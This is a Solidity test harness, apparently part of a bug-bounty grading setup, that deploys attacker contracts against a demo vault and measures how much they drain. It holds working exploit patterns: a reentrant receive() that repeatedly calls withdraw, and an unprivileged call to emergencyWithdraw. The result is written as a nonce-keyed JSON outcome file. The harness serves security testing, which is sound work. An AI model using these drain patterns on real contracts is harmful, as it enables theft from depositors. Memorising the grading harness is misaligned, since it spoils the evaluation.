// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {VaultDemo} from "../src/VaultDemo.sol";

interface ImpactHarnessVm {
    function deal(address account, uint256 newBalance) external;
    function envString(string calldata name) external returns (string memory value);
    function toString(uint256 value) external returns (string memory);
    function writeFile(string calldata path, string calldata data) external;
}

contract UnprivilegedImpactCaller {
    function attack(VaultDemo vault) external {
        vault.emergencyWithdraw();
    }

    receive() external payable {}
}

contract ReentrantImpactCaller {
    VaultDemo private immutable vault;

    constructor(VaultDemo target) {
        vault = target;
    }

    function deposit() external payable {
        vault.deposit{value: msg.value}();
    }

    function attack() external {
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) vault.withdraw();
    }
}

contract PinnedImpactHarness {
    ImpactHarnessVm private constant vm =
        ImpactHarnessVm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function testMeasureAccessControlImpact() external {
        vm.deal(address(this), 1 ether);
        VaultDemo vault = new VaultDemo();
        vault.deposit{value: 1 ether}();
        uint256 initialVaultBalance = address(vault).balance;

        UnprivilegedImpactCaller attacker = new UnprivilegedImpactCaller();
        uint256 attackerBalanceBefore = address(attacker).balance;
        attacker.attack(vault);

        uint256 extracted = address(attacker).balance - attackerBalanceBefore;
        uint256 fundsExtractedBps = extracted * 10_000 / initialVaultBalance;
        bool privilegedFunctionReached =
            extracted > 0 && address(vault).balance < initialVaultBalance;
        require(fundsExtractedBps == 10_000, "access-control measurement mismatch");
        require(privilegedFunctionReached, "privileged path was not reached");
        _writeResult("access_control", fundsExtractedBps, privilegedFunctionReached);
    }

    function testMeasureReentrancyImpact() external {
        vm.deal(address(this), 11 ether);
        VaultDemo vault = new VaultDemo();
        vault.deposit{value: 10 ether}();
        uint256 initialOtherDepositorsBalance = address(vault).balance;

        ReentrantImpactCaller attacker = new ReentrantImpactCaller(vault);
        attacker.deposit{value: 1 ether}();
        attacker.attack();

        uint256 fundsExtracted = address(attacker).balance - 1 ether;
        uint256 fundsExtractedBps =
            fundsExtracted * 10_000 / initialOtherDepositorsBalance;
        require(fundsExtractedBps == 10_000, "reentrancy measurement mismatch");
        _writeResult("reentrancy", fundsExtractedBps, false);
    }

    function _writeResult(
        string memory bugClass,
        uint256 fundsExtractedBps,
        bool privilegedFunctionReached
    ) private {
        string memory nonce = vm.envString("BOUNTYGATE_RUN_NONCE");
        string memory result = string.concat(
            '{"nonce":"',
            nonce,
            '","bugClass":"',
            bugClass,
            '","fundsExtractedBps":',
            vm.toString(fundsExtractedBps),
            ',"privilegedFunctionReached":',
            privilegedFunctionReached ? "true" : "false",
            "}"
        );
        vm.writeFile(string.concat("/outcome/", nonce, ".json"), result);
    }
}
